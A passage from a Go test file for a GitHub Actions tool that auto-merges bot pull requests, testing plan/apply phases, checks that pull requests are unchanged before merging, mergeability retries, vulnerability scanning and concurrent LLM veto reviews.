				802: {&initialPR, &initialPR, &initialPR},
			},
		}

		cfg := &Config{
			AllowedBots: defaultAllowedBots,
			MergeMethod: "squash",
		}
		meta := workflowmeta.Metadata{ServerURL: "https://github.com", Repository: "kachick/workflows"}

		if err := execute(context.Background(), cfg, runner, nil, nil, meta); err != nil {
			t.Fatalf("unexpected error: %v", err)
		}

		if len(runner.mergedPRs) != 0 {
			t.Errorf("expected no PR to be merged, got %v", runner.mergedPRs)
		}
		if runner.fetchPRCalls[802] != mergeableRetryMaxAttempts {
			t.Errorf("expected %d fetchPR calls, got %d", mergeableRetryMaxAttempts, runner.fetchPRCalls[802])
		}
	})
}

func TestReasonDocsExist(t *testing.T) {
	if os.Getenv("MINIMIZED_ASSETS") != "" {
		t.Skip("skipping doc existence test because non-Go assets are excluded from fileset")
	}

	docs := []string{
		docReasonUnknownMergeable,
		docReasonConflicting,
	}

	repoRoot := filepath.Join("..", "..")

	for _, doc := range docs {
		fullPath := filepath.Join(repoRoot, filepath.FromSlash(doc))
		info, err := os.Stat(fullPath)
		if err != nil {
			t.Errorf("reason doc %q does not exist: %v", doc, err)
			continue
		}
		if info.Size() == 0 {
			t.Errorf("reason doc %q is empty", doc)
		}
	}
}

func TestExecuteLogGrouping(t *testing.T) {
	t.Setenv("GITHUB_ACTIONS", "true")

	validChecks := []StatusCheckItem{
		{Status: "COMPLETED", Conclusion: "SUCCESS"},
	}

	runner := &mockRunner{
		prs: []PullRequest{
			{
				Number:            901,
				Title:             "Grouped bot PR",
				Body:              validRenovateBody,
				Author:            Author{Login: "app/renovate"},
				HeadRefOID:        "sha901",
				BaseRefName:       "main",
				Mergeable:         "MERGEABLE",
				StatusCheckRollup: validChecks,
			},
		},
	}

	cfg := &Config{
		AllowedBots: defaultAllowedBots,
		MergeMethod: "squash",
		Reviewer:    "kachick",
	}

	oldStdout := os.Stdout
	r, w, err := os.Pipe()
	if err != nil {
		t.Fatalf("failed to create pipe: %v", err)
	}
	os.Stdout = w

	execErr := execute(context.Background(), cfg, runner, nil, nil, workflowmeta.Metadata{})
	w.Close()
	os.Stdout = oldStdout

	if execErr != nil {
		t.Fatalf("unexpected error: %v", execErr)
	}

	var buf bytes.Buffer
	if _, err := io.Copy(&buf, r); err != nil {
		t.Fatalf("failed to read captured stdout: %v", err)
	}
	output := buf.String()

	expectedGroup := "::group::PR #901: Grouped bot PR\n"
	if !strings.Contains(output, expectedGroup) {
		t.Errorf("expected output to contain %q, got:\n%s", expectedGroup, output)
	}
	if !strings.Contains(output, "::endgroup::\n") {
		t.Errorf("expected output to contain endgroup marker, got:\n%s", output)
	}
}

func TestScanDirectoryWithoutLockfiles(t *testing.T) {
	if _, err := exec.LookPath("osv-scanner"); err != nil {
		t.Skip("osv-scanner binary not available in PATH, skipping live scan test")
	}

	emptyDir := t.TempDir()
	res, err := scanDirectory(context.Background(), emptyDir, "")
	if err != nil {
		t.Fatalf("expected scanDirectory to succeed on directory without lockfiles, got error: %v", err)
	}
	if res.sourceCount != 0 {
		t.Errorf("expected 0 sources scanned, got %d", res.sourceCount)
	}
	if len(res.findings) != 0 {
		t.Errorf("expected 0 vulnerability findings, got %v", res.findings)
	}
}

func TestScanDirectoryWithCleanLockfile(t *testing.T) {
	if _, err := exec.LookPath("osv-scanner"); err != nil {
		t.Skip("osv-scanner binary not available in PATH, skipping live scan test")
	}

	dir := t.TempDir()
	goModContent := "module example.com/test\n\ngo 1.24\n\nrequire github.com/google/go-cmp v0.7.0\n"
	if err := os.WriteFile(filepath.Join(dir, "go.mod"), []byte(goModContent), 0o600); err != nil {
		t.Fatalf("failed to write go.mod: %v", err)
	}

	res, err := scanDirectory(context.Background(), dir, "")
	if err != nil {
		t.Fatalf("expected scanDirectory to succeed on directory with clean lockfile, got error: %v", err)
	}
	if res.sourceCount != 1 {
		t.Errorf("expected 1 source scanned, got %d", res.sourceCount)
	}
	if len(res.findings) != 0 {
		t.Errorf("expected 0 vulnerability findings, got %v", res.findings)
	}
}

func TestParseConfigModeAndPlanFile(t *testing.T) {
	t.Run("default mode is all", func(t *testing.T) {
		cfg, err := parseConfig(nil)
		if err != nil {
			t.Fatalf("unexpected error: %v", err)
		}
		if cfg.Mode != ModeAll {
			t.Errorf("expected default mode %q, got %q", ModeAll, cfg.Mode)
		}
	})

	t.Run("plan and apply accept plan-file", func(t *testing.T) {
		for _, mode := range []string{ModePlan, ModeApply} {
			cfg, err := parseConfig([]string{"--mode=" + mode, "--plan-file=/tmp/plan.json"})
			if err != nil {
				t.Fatalf("mode %s: unexpected error: %v", mode, err)
			}
			if cfg.Mode != mode || cfg.PlanFile != "/tmp/plan.json" {
				t.Errorf("got mode=%q plan-file=%q", cfg.Mode, cfg.PlanFile)
			}
		}
	})

	t.Run("invalid mode fails", func(t *testing.T) {
		if _, err := parseConfig([]string{"--mode=dry-run"}); err == nil {
			t.Errorf("expected error for invalid mode, got nil")
		}
	})

	t.Run("missing plan-file fails for plan and apply", func(t *testing.T) {
		for _, mode := range []string{ModePlan, ModeApply} {
			if _, err := parseConfig([]string{"--mode=" + mode}); err == nil {
				t.Errorf("expected error for mode %s without --plan-file, got nil", mode)
			}
		}
	})
}

func TestDefaultCommandRunnerMergePRRequiresHeadRefOID(t *testing.T) {
	runner := &DefaultCommandRunner{}
	if err := runner.MergePR(context.Background(), 42, "squash", ""); err == nil {
		t.Fatalf("expected error when headRefOID is empty, got nil")
	}
	if err := runner.MergePR(context.Background(), 42, "squash", "   "); err == nil {
		t.Fatalf("expected error when headRefOID is whitespace, got nil")
	}
}

func TestPlanAndApplyTwoPhase(t *testing.T) {
	validChecks := []StatusCheckItem{
		{Status: "COMPLETED", Conclusion: "SUCCESS"},
	}

	t.Run("plan performs no writes and apply executes all actions with combined summary", func(t *testing.T) {
		tmpDir := t.TempDir()
		planFile := filepath.Join(tmpDir, "automerge-plan.json")
		summaryFile := filepath.Join(tmpDir, "step_summary.md")
		t.Setenv("GITHUB_STEP_SUMMARY", summaryFile)

		runner := &mockRunner{
			prs: []PullRequest{
				{
					Number:            101,
					Title:             "Mergeable PR",
					Body:              validRenovateBody,
					Author:            Author{Login: "app/renovate"},
					HeadRefOID:        "abc1234",
					BaseRefName:       "main",
					Mergeable:         "MERGEABLE",
					StatusCheckRollup: validChecks,
				},
				{
					Number:            102,
					Title:             "Merge fail PR",
					Body:              validRenovateBody,
					Author:            Author{Login: "app/renovate"},
					HeadRefOID:        "def5678",
					BaseRefName:       "main",
					Mergeable:         "MERGEABLE",
					StatusCheckRollup: validChecks,
				},
				{
					Number:            103,
					Title:             "Bump foo from 1.0.0 to 2.0.0",
					Author:            Author{Login: "app/dependabot"},
					HeadRefOID:        "111aaaa",
					BaseRefName:       "main",
					Mergeable:         "MERGEABLE",
					StatusCheckRollup: validChecks,
				},
				{
					Number:            104,
					Title:             "Vetoed PR",
					Body:              validRenovateBody,
					Author:            Author{Login: "app/renovate"},
					HeadRefOID:        "222bbbb",
					BaseRefName:       "main",
					Mergeable:         "MERGEABLE",
					StatusCheckRollup: validChecks,
				},
				{
					Number:            105,
					Title:             "Draft PR",
					Body:              validRenovateBody,
					Author:            Author{Login: "app/renovate"},
					IsDraft:           true,
					Mergeable:         "MERGEABLE",
					StatusCheckRollup: validChecks,
				},
			},
			mergeErrOn: map[int]error{
				102: errors.New("head branch was modified"),
			},
		}

		reviewer := &mockReviewer{
			reviews: map[int]vetoDecision{
				101: {Veto: false, Reason: "safe"},
				102: {Veto: false, Reason: "safe"},
				104: {Veto: true, Reason: "suspicious change"},
			},
		}

		cfg := &Config{
			Mode:         ModePlan,
			PlanFile:     planFile,
			AllowedBots:  defaultAllowedBots,
			MergeMethod:  "squash",
			LLMVeto:      true,
			GeminiAPIKey: "dummy-key",
			GeminiModel:  "gemini-flash-latest",
			Reviewer:     "kachick",
		}
		meta := workflowmeta.Metadata{ServerURL: "https://github.com", Repository: "kachick/workflows"}

		plan, err := planExecution(context.Background(), cfg, runner, reviewer, nil, meta)
		if err != nil {
			t.Fatalf("planExecution failed: %v", err)
		}

		// Plan phase must never call write methods
		if len(runner.mergedPRs) != 0 || len(runner.ensuredLabels) != 0 || len(runner.addedLabels) != 0 ||
			len(runner.comments) != 0 || len(runner.requestedChanges) != 0 || len(runner.requestedReviewers) != 0 {
			t.Fatalf("planExecution performed unexpected writes: merged=%v labels=%v added=%v comments=%v reviews=%v reviewers=%v",
				runner.mergedPRs, runner.ensuredLabels, runner.addedLabels, runner.comments, runner.requestedChanges, runner.requestedReviewers)
		}

		if len(plan.Results) != 1 || plan.Results[0].Number != 105 {
			t.Fatalf("expected 1 plan result for PR 105, got %+v", plan.Results)
		}
		if len(plan.Actions) != 4 {
			t.Fatalf("expected 4 planned actions, got %d", len(plan.Actions))
		}

		// Write and re-read plan file
		if err := writePlanFile(planFile, plan); err != nil {
			t.Fatalf("writePlanFile failed: %v", err)
		}
		if _, err := os.Stat(summaryFile); !os.IsNotExist(err) {
			t.Errorf("expected step summary not to be written during plan with actions, got err=%v", err)
		}

		loaded, err := readPlanFile(planFile)
		if err != nil {
			t.Fatalf("readPlanFile failed: %v", err)
		}

		applyCfg := &Config{
			Mode:        ModeApply,
			PlanFile:    planFile,
			AllowedBots: defaultAllowedBots,
			MergeMethod: "squash",
			Reviewer:    "kachick",
		}
		summaries := applyPlan(context.Background(), applyCfg, runner, loaded, meta)
		writeStepSummary(summaries, meta)

		if !slices.Equal(runner.mergedPRs, []int{101}) {
			t.Errorf("expected merged PRs [101], got %v", runner.mergedPRs)
		}
		if runner.mergedHeadOIDs[101] != "abc1234" {
			t.Errorf("expected headRefOid abc1234 for PR 101, got %q", runner.mergedHeadOIDs[101])
		}
		if !slices.Equal(runner.addedLabels[103], []string{blockedLabelName}) {
			t.Errorf("expected PR 103 blocked label, got %v", runner.addedLabels[103])
		}
		if !slices.Equal(runner.addedLabels[104], []string{vetoLabelName}) {
			t.Errorf("expected PR 104 veto label, got %v", runner.addedLabels[104])
		}
		if len(runner.requestedChanges[103]) != 1 || len(runner.requestedChanges[104]) != 1 {
			t.Errorf("expected REQUEST_CHANGES reviews on 103 and 104, got %v", runner.requestedChanges)
		}
		if !slices.Equal(runner.requestedReviewers[103], []string{"kachick"}) ||
			!slices.Equal(runner.requestedReviewers[104], []string{"kachick"}) {
			t.Errorf("expected reviewer kachick on 103 and 104, got %v", runner.requestedReviewers)
		}

		byPR := make(map[int]PRSummaryResult, len(summaries))
		for _, s := range summaries {
			byPR[s.Number] = s
		}
		if byPR[101].Action != ActionMerged || byPR[102].Action != ActionSkipped ||
			byPR[103].Action != ActionBlocked || byPR[104].Action != ActionVetoed ||
			byPR[105].Action != ActionSkipped {
			t.Errorf("unexpected summary actions: %+v", byPR)
		}

		summaryBytes, err := os.ReadFile(summaryFile)
		if err != nil {
			t.Fatalf("failed to read step summary: %v", err)
		}
		summary := string(summaryBytes)
		for _, want := range []string{"#101", "#102", "#103", "#104", "#105"} {
			if !strings.Contains(summary, want) {
				t.Errorf("expected combined step summary to contain %s, got:\n%s", want, summary)
			}
		}
	})

	t.Run("plan writes has_actions=false and step summary when only skips or already-labeled PRs", func(t *testing.T) {
		tmpDir := t.TempDir()
		outputFile := filepath.Join(tmpDir, "github_output")
		summaryFile := filepath.Join(tmpDir, "step_summary.md")
		t.Setenv("GITHUB_OUTPUT", outputFile)
		t.Setenv("GITHUB_STEP_SUMMARY", summaryFile)

		runner := &mockRunner{
			prs: []PullRequest{
				{
					Number:            201,
					Title:             "Draft PR",
					Author:            Author{Login: "app/renovate"},
					IsDraft:           true,
					Mergeable:         "MERGEABLE",
					StatusCheckRollup: validChecks,
				},
				{
					Number:            202,
					Title:             "Already blocked PR",
					Author:            Author{Login: "app/dependabot"},
					Mergeable:         "MERGEABLE",
					StatusCheckRollup: validChecks,
					Labels:            []Label{{Name: blockedLabelName}},
				},
			},
		}

		cfg := &Config{
			Mode:        ModePlan,
			AllowedBots: defaultAllowedBots,
			MergeMethod: "squash",
		}
		meta := workflowmeta.Metadata{ServerURL: "https://github.com", Repository: "kachick/workflows"}

		plan, err := planExecution(context.Background(), cfg, runner, nil, nil, meta)
		if err != nil {
			t.Fatalf("planExecution failed: %v", err)
		}
		if len(plan.Actions) != 0 {
			t.Fatalf("expected 0 planned actions, got %+v", plan.Actions)
		}
		if err := writeGitHubOutput("has_actions", "false"); err != nil {
			t.Fatalf("writeGitHubOutput failed: %v", err)
		}
		writeStepSummary(plan.Results, meta)

		outBytes, err := os.ReadFile(outputFile)
		if err != nil {
			t.Fatalf("failed to read GITHUB_OUTPUT: %v", err)
		}
		if strings.TrimSpace(string(outBytes)) != "has_actions=false" {
			t.Errorf("expected has_actions=false, got %q", string(outBytes))
		}

		summaryBytes, err := os.ReadFile(summaryFile)
		if err != nil {
			t.Fatalf("failed to read step summary: %v", err)
		}
		summary := string(summaryBytes)
		if !strings.Contains(summary, "#201") || !strings.Contains(summary, "#202") {
			t.Errorf("expected step summary to contain #201 and #202, got:\n%s", summary)
		}
	})

	t.Run("readPlanFile rejects unknown JSON fields", func(t *testing.T) {
		tmpDir := t.TempDir()
		badPlan := filepath.Join(tmpDir, "bad-plan.json")
		if err := os.WriteFile(badPlan, []byte(`{"results":[],"actions":[],"extra":true}`), 0o600); err != nil {
			t.Fatalf("failed to write bad plan: %v", err)
		}
		if _, err := readPlanFile(badPlan); err == nil {
			t.Fatalf("expected error for unknown JSON member, got nil")
		}
	})
}

func TestApplyActionTOCTOU(t *testing.T) {
	validChecks := []StatusCheckItem{
		{Status: "COMPLETED", Conclusion: "SUCCESS"},
	}
	cfg := &Config{
		Mode:        ModeApply,
		AllowedBots: defaultAllowedBots,
		MergeMethod: "squash",
		Reviewer:    "kachick",
	}
	meta := workflowmeta.Metadata{ServerURL: "https://github.com", Repository: "kachick/workflows"}

	t.Run("merge skips when veto label was added after plan", func(t *testing.T) {
		runner := &mockRunner{
			prs: []PullRequest{
				{
					Number:            301,
					Title:             "Renovate PR",
					Body:              validRenovateBody,
					Author:            Author{Login: "app/renovate"},
					HeadRefOID:        "sha301",
					BaseRefName:       "main",
					Mergeable:         "MERGEABLE",
					StatusCheckRollup: validChecks,
					Labels:            []Label{{Name: vetoLabelName}},
				},
			},
		}
		action := PlannedAction{
			Kind:        ActionKindMerge,
			Number:      301,
			Title:       "Renovate PR",
			Author:      "app/renovate",
			HeadRefOID:  "sha301",
			BaseRefName: "main",
			Source:      SourceMerge,
		}
		res := applyAction(context.Background(), cfg, runner, action, meta)
		if res.Action != ActionSkipped || res.Source != SourceLabel {
			t.Fatalf("expected Skipped/Label, got %+v", res)
		}
		if len(runner.mergedPRs) != 0 || len(runner.comments) != 0 {
			t.Errorf("expected no merge or comment, got merged=%v comments=%v", runner.mergedPRs, runner.comments)
		}
	})

	t.Run("merge skips when Copilot approval was withdrawn after plan", func(t *testing.T) {
		runner := &mockRunner{
			prs: []PullRequest{
				{
					Number:            302,
					Title:             "Copilot PR",
					Author:            Author{Login: "app/copilot-swe-agent"},
					HeadRefOID:        "sha302",
					BaseRefName:       "main",
					Mergeable:         "MERGEABLE",
					StatusCheckRollup: validChecks,
					LatestReviews: []Review{
						{
							Author:            Author{Login: "kachick"},
							AuthorAssociation: "OWNER",
							State:             "DISMISSED",
						},
					},
				},
			},
		}
		action := PlannedAction{
			Kind:        ActionKindMerge,
			Number:      302,
			Title:       "Copilot PR",
			Author:      "app/copilot-swe-agent",
			HeadRefOID:  "sha302",
			BaseRefName: "main",
			Source:      SourceMerge,
		}
		res := applyAction(context.Background(), cfg, runner, action, meta)
		if res.Action != ActionSkipped || res.Source != SourceReview {
			t.Fatalf("expected Skipped/Review approval, got %+v", res)
		}
		if len(runner.mergedPRs) != 0 {
			t.Errorf("expected no merge, got merged=%v", runner.mergedPRs)
		}
	})

	for _, kind := range []ActionKind{ActionKindMerge, ActionKindBlock, ActionKindVeto} {
		t.Run(fmt.Sprintf("%s skips when headRefOid changed", kind), func(t *testing.T) {
			runner := &mockRunner{
				prs: []PullRequest{
					{
						Number:            303,
						Title:             "Updated PR",
						Body:              validRenovateBody,
						Author:            Author{Login: "app/renovate"},
						HeadRefOID:        "new-sha",
						BaseRefName:       "main",
						Mergeable:         "MERGEABLE",
						StatusCheckRollup: validChecks,
					},
				},
			}
			action := PlannedAction{
				Kind:        kind,
				Number:      303,
				Title:       "Updated PR",
				Author:      "app/renovate",
				HeadRefOID:  "old-sha",
				BaseRefName: "main",
				Source:      SourceLLMVeto,
				Reason:      "risk",
			}
			res := applyAction(context.Background(), cfg, runner, action, meta)
			if res.Action != ActionSkipped {
				t.Fatalf("expected Skipped, got %+v", res)
			}
			if len(runner.mergedPRs) != 0 || len(runner.addedLabels) != 0 ||
				len(runner.requestedChanges) != 0 || len(runner.requestedReviewers) != 0 {
				t.Errorf("expected no writes on head mismatch, got merged=%v labels=%v reviews=%v reviewers=%v",
					runner.mergedPRs, runner.addedLabels, runner.requestedChanges, runner.requestedReviewers)
			}
		})

		t.Run(fmt.Sprintf("%s skips when FetchPR returns error", kind), func(t *testing.T) {
			runner := &mockRunner{
				fetchPRErrOn: map[int]error{
					304: errors.New("api 502"),
				},
			}
			action := PlannedAction{
				Kind:        kind,
				Number:      304,
				Title:       "Unreachable PR",
				Author:      "app/renovate",
				HeadRefOID:  "sha304",
				BaseRefName: "main",
				Source:      SourceVersionBump,
				Reason:      "major bump",
			}
			res := applyAction(context.Background(), cfg, runner, action, meta)
			if res.Action != ActionSkipped {
				t.Fatalf("expected Skipped, got %+v", res)
			}
			if len(runner.mergedPRs) != 0 || len(runner.addedLabels) != 0 ||
				len(runner.requestedChanges) != 0 || len(runner.requestedReviewers) != 0 {
				t.Errorf("expected no writes on FetchPR error, got merged=%v labels=%v reviews=%v reviewers=%v",
					runner.mergedPRs, runner.addedLabels, runner.requestedChanges, runner.requestedReviewers)
			}
		})

		t.Run(fmt.Sprintf("%s skips when baseRefName changed", kind), func(t *testing.T) {
			runner := &mockRunner{
				prs: []PullRequest{
					{
						Number:            305,
						Title:             "Retargeted PR",
						Body:              validRenovateBody,
						Author:            Author{Login: "app/renovate"},
						HeadRefOID:        "sha305",
						BaseRefName:       "release",
						Mergeable:         "MERGEABLE",
						StatusCheckRollup: validChecks,
					},
				},
			}
			action := PlannedAction{
				Kind:        kind,
				Number:      305,
				Title:       "Retargeted PR",
				Author:      "app/renovate",
				HeadRefOID:  "sha305",
				BaseRefName: "main",
				Source:      SourceMerge,
				Reason:      "eligible",
			}
			res := applyAction(context.Background(), cfg, runner, action, meta)
			if res.Action != ActionSkipped {
				t.Fatalf("expected Skipped, got %+v", res)
			}
			if len(runner.mergedPRs) != 0 || len(runner.addedLabels) != 0 ||
				len(runner.requestedChanges) != 0 || len(runner.requestedReviewers) != 0 {
				t.Errorf("expected no writes on baseRefName mismatch, got merged=%v labels=%v reviews=%v reviewers=%v",
					runner.mergedPRs, runner.addedLabels, runner.requestedChanges, runner.requestedReviewers)
			}
		})
	}

	t.Run("block skips when block condition no longer applies", func(t *testing.T) {
		runner := &mockRunner{
			prs: []PullRequest{
				{
					Number:            306,
					Title:             "Bump foo from 1.0.0 to 1.1.0",
					Author:            Author{Login: "app/dependabot"},
					HeadRefOID:        "sha306",
					BaseRefName:       "main",
					Mergeable:         "MERGEABLE",
					StatusCheckRollup: validChecks,
				},
			},
		}
		action := PlannedAction{
			Kind:        ActionKindBlock,
			Number:      306,
			Title:       "Bump foo from 1.0.0 to 2.0.0",
			Author:      "app/dependabot",
			HeadRefOID:  "sha306",
			BaseRefName: "main",
			Source:      SourceVersionBump,
			Reason:      "disallowed dependabot bump: major update (1.0.0 -> 2.0.0)",
		}
		res := applyAction(context.Background(), cfg, runner, action, meta)
		if res.Action != ActionSkipped {
			t.Fatalf("expected Skipped when block condition cleared, got %+v", res)
		}
		if len(runner.addedLabels) != 0 || len(runner.requestedChanges) != 0 || len(runner.requestedReviewers) != 0 {
			t.Errorf("expected no label or review writes, got labels=%v reviews=%v reviewers=%v",
				runner.addedLabels, runner.requestedChanges, runner.requestedReviewers)
		}
	})

	for _, kind := range []ActionKind{ActionKindMerge, ActionKindBlock, ActionKindVeto} {
		for _, state := range []string{"CLOSED", "MERGED", ""} {
			t.Run(fmt.Sprintf("%s skips when PR state is %q", kind, state), func(t *testing.T) {
				runner := &mockRunner{
					preserveEmptyState: true,
					prs: []PullRequest{
						{
							Number:            307,
							State:             state,
							Title:             "Closed or merged PR",
							Body:              validRenovateBody,
							Author:            Author{Login: "app/renovate"},
							HeadRefOID:        "sha307",
							BaseRefName:       "main",
							Mergeable:         "MERGEABLE",
							StatusCheckRollup: validChecks,
						},
					},
				}
				action := PlannedAction{
					Kind:        kind,
					Number:      307,
					Title:       "Closed or merged PR",
					Author:      "app/renovate",
					HeadRefOID:  "sha307",
					BaseRefName: "main",
					Source:      SourceLLMVeto,
					Reason:      "risk",
				}
				res := applyAction(context.Background(), cfg, runner, action, meta)
				if res.Action != ActionSkipped {
					t.Fatalf("expected Skipped for state %q, got %+v", state, res)
				}
				if len(runner.mergedPRs) != 0 || len(runner.addedLabels) != 0 ||
					len(runner.requestedChanges) != 0 || len(runner.requestedReviewers) != 0 {
					t.Errorf("expected no writes for state %q, got merged=%v labels=%v reviews=%v reviewers=%v",
						state, runner.mergedPRs, runner.addedLabels, runner.requestedChanges, runner.requestedReviewers)
				}
			})
		}
	}

	t.Run("veto skips when PR became draft after plan", func(t *testing.T) {
		runner := &mockRunner{
			prs: []PullRequest{
				{
					Number:            308,
					State:             "OPEN",
					Title:             "Now draft PR",
					Body:              validRenovateBody,
					Author:            Author{Login: "app/renovate"},
					HeadRefOID:        "sha308",
					BaseRefName:       "main",
					IsDraft:           true,
					Mergeable:         "MERGEABLE",
					StatusCheckRollup: validChecks,
				},
			},
		}
		action := PlannedAction{
			Kind:        ActionKindVeto,
			Number:      308,
			Title:       "Now draft PR",
			Author:      "app/renovate",
			HeadRefOID:  "sha308",
			BaseRefName: "main",
			Source:      SourceLLMVeto,
			Reason:      "risk",
		}
		res := applyAction(context.Background(), cfg, runner, action, meta)
		if res.Action != ActionSkipped || res.Source != SourceDraft {
			t.Fatalf("expected Skipped/Draft, got %+v", res)
		}
		if len(runner.addedLabels) != 0 || len(runner.requestedChanges) != 0 || len(runner.requestedReviewers) != 0 {
			t.Errorf("expected no writes for draft PR, got labels=%v reviews=%v reviewers=%v",
				runner.addedLabels, runner.requestedChanges, runner.requestedReviewers)
		}
	})

	t.Run("merge retries when mergeable is temporarily UNKNOWN after prior merge", func(t *testing.T) {
		origInterval := mergeableRetryInterval
		mergeableRetryInterval = time.Millisecond
		t.Cleanup(func() { mergeableRetryInterval = origInterval })

		unknownPR := PullRequest{
			Number:            309,
			State:             "OPEN",
			Title:             "Update dprint plugins",
			Body:              validRenovateBody,
			Author:            Author{Login: "app/renovate"},
			HeadRefOID:        "sha309",
			BaseRefName:       "main",
			Mergeable:         "UNKNOWN",
			StatusCheckRollup: validChecks,
		}
		mergeablePR := unknownPR
		mergeablePR.Mergeable = "MERGEABLE"

		runner := &mockRunner{
			fetchPRResponses: map[int][]*PullRequest{
				309: {&unknownPR, &mergeablePR},
			},
		}
		action := PlannedAction{
			Kind:        ActionKindMerge,
			Number:      309,
			Title:       "Update dprint plugins",
			Author:      "app/renovate",
			HeadRefOID:  "sha309",
			BaseRefName: "main",
			Source:      SourceMerge,
		}
		res := applyAction(context.Background(), cfg, runner, action, meta)
		if res.Action != ActionMerged {
			t.Fatalf("expected Merged after UNKNOWN retry, got %+v", res)
		}
		if len(runner.mergedPRs) != 1 || runner.mergedPRs[0] != 309 {
			t.Errorf("expected PR 309 to be merged, got %v", runner.mergedPRs)
		}
		if runner.fetchPRCalls[309] != 2 {
			t.Errorf("expected 2 fetchPR calls (initial + 1 retry), got %d", runner.fetchPRCalls[309])
		}
	})

	t.Run("merge skips when headRefOid changes during mergeable retry", func(t *testing.T) {
		origInterval := mergeableRetryInterval
		mergeableRetryInterval = time.Millisecond
		t.Cleanup(func() { mergeableRetryInterval = origInterval })

		unknownPR := PullRequest{
			Number:            310,
			State:             "OPEN",
			Title:             "Update dprint plugins",
			Body:              validRenovateBody,
			Author:            Author{Login: "app/renovate"},
			HeadRefOID:        "sha310-old",
			BaseRefName:       "main",
			Mergeable:         "UNKNOWN",
			StatusCheckRollup: validChecks,
		}
		changedPR := unknownPR
		changedPR.Mergeable = "MERGEABLE"
		changedPR.HeadRefOID = "sha310-new"

		runner := &mockRunner{
			fetchPRResponses: map[int][]*PullRequest{
				310: {&unknownPR, &changedPR},
			},
		}
		action := PlannedAction{
			Kind:        ActionKindMerge,
			Number:      310,
			Title:       "Update dprint plugins",
			Author:      "app/renovate",
			HeadRefOID:  "sha310-old",
			BaseRefName: "main",
			Source:      SourceMerge,
		}
		res := applyAction(context.Background(), cfg, runner, action, meta)
		if res.Action != ActionSkipped {
			t.Fatalf("expected Skipped when head changed during retry, got %+v", res)
		}
		if len(runner.mergedPRs) != 0 {
			t.Errorf("expected no merge when head changed during retry, got %v", runner.mergedPRs)
		}
		if runner.fetchPRCalls[310] != 2 {
			t.Errorf("expected 2 fetchPR calls (initial + 1 retry), got %d", runner.fetchPRCalls[310])
		}
	})
}

func TestPlanHasMerges(t *testing.T) {
	if planHasMerges(nil) {
		t.Error("expected false for nil plan")
	}
	if planHasMerges(&ExecutionPlan{}) {
		t.Error("expected false for empty plan")
	}
	if planHasMerges(&ExecutionPlan{Actions: []PlannedAction{{Kind: ActionKindBlock}, {Kind: ActionKindVeto}}}) {
		t.Error("expected false when only block and veto actions exist")
	}
	if !planHasMerges(&ExecutionPlan{Actions: []PlannedAction{{Kind: ActionKindBlock}, {Kind: ActionKindMerge}}}) {
		t.Error("expected true when a merge action exists")
	}
}

func TestPlanExecutionLLMVetoConcurrent(t *testing.T) {
	validChecks := []StatusCheckItem{
		{Status: "COMPLETED", Conclusion: "SUCCESS"},
	}
	makePR := func(num int) PullRequest {
		return PullRequest{
			Number:            num,
			Title:             fmt.Sprintf("PR %d", num),
			Body:              validRenovateBody,
			Author:            Author{Login: "app/renovate"},
			HeadRefOID:        fmt.Sprintf("sha%d", num),
			BaseRefName:       "main",
			Mergeable:         "MERGEABLE",
			StatusCheckRollup: validChecks,
		}
	}
	cfg := &Config{
		Mode:         ModePlan,
		AllowedBots:  defaultAllowedBots,
		MergeMethod:  "squash",
		LLMVeto:      true,
		GeminiAPIKey: "dummy-key",
		GeminiModel:  "gemini-helium",
		Reviewer:     "kachick",
	}

	t.Run("runs reviews concurrently and preserves PR order", func(t *testing.T) {
		runner := &mockRunner{
			prs: []PullRequest{makePR(501), makePR(502), makePR(503)},
		}

		allEntered := make(chan struct{})
		pr503Done := make(chan struct{})
		pr502Done := make(chan struct{})
		var entered atomic.Int32

		reviewer := &mockReviewer{
			onReview: func(ctx context.Context, pr PullRequest, _ string) (bool, string, error) {
				if entered.Add(1) == 3 {
					close(allEntered)
				}
				select {
				case <-allEntered:
				case <-ctx.Done():
					return false, "", ctx.Err()
				}

				// Complete in reverse order (#503 -> #502 error -> #501) to verify deterministic output order.
				switch pr.Number {
				case 503:
					defer close(pr503Done)
					return true, "suspicious diff", nil
				case 502:
					<-pr503Done
					defer close(pr502Done)
					return false, "", errors.New("flex timeout")
				default:
					<-pr502Done
					return false, "safe", nil
				}
			},
		}

		ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
		defer cancel()

		plan, err := planExecution(ctx, cfg, runner, reviewer, nil, workflowmeta.Metadata{})
		if err != nil {
			t.Fatalf("planExecution failed: %v", err)
		}

		if len(plan.Results) != 1 || plan.Results[0].Number != 502 || plan.Results[0].Action != ActionSkipped {
			t.Fatalf("expected PR #502 skipped in results, got %+v", plan.Results)
		}
		if len(plan.Actions) != 2 {
			t.Fatalf("expected 2 planned actions, got %+v", plan.Actions)
		}
		if plan.Actions[0].Number != 501 || plan.Actions[0].Kind != ActionKindMerge {
			t.Errorf("expected first action to be merge for PR #501, got %+v", plan.Actions[0])
		}
		if plan.Actions[1].Number != 503 || plan.Actions[1].Kind != ActionKindVeto {
			t.Errorf("expected second action to be veto for PR #503, got %+v", plan.Actions[1])
		}
	})

	t.Run("caps concurrent reviews at maxConcurrentLLM", func(t *testing.T) {
		origLimit := maxConcurrentLLM
		maxConcurrentLLM = 2
		t.Cleanup(func() { maxConcurrentLLM = origLimit })

		runner := &mockRunner{
			prs: []PullRequest{makePR(601), makePR(602), makePR(603), makePR(604), makePR(605)},
		}

		var inFlight atomic.Int32
		var maxInFlight atomic.Int32
		twoInFlight := make(chan struct{})
		var once sync.Once

		reviewer := &mockReviewer{
			onReview: func(ctx context.Context, _ PullRequest, _ string) (bool, string, error) {
				cur := inFlight.Add(1)
				defer inFlight.Add(-1)

				for {
					prev := maxInFlight.Load()
					if cur <= prev || maxInFlight.CompareAndSwap(prev, cur) {
						break
					}
				}
				if cur >= 2 {
					once.Do(func() { close(twoInFlight) })
				}
				select {
				case <-twoInFlight:
				case <-ctx.Done():
					return false, "", ctx.Err()
				}
				return false, "safe", nil
			},
		}

		ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
		defer cancel()

		plan, err := planExecution(ctx, cfg, runner, reviewer, nil, workflowmeta.Metadata{})
		if err != nil {
			t.Fatalf("planExecution failed: %v", err)
		}

		if got := maxInFlight.Load(); got != 2 {
			t.Errorf("expected maxInFlight == 2, got %d", got)
		}
		if len(plan.Actions) != 5 {
			t.Fatalf("expected 5 merge actions, got %d", len(plan.Actions))
		}
		for i, wantNum := range []int{601, 602, 603, 604, 605} {
			if plan.Actions[i].Number != wantNum {
				t.Errorf("action[%d].Number = %d, want %d", i, plan.Actions[i].Number, wantNum)
			}
		}
	})

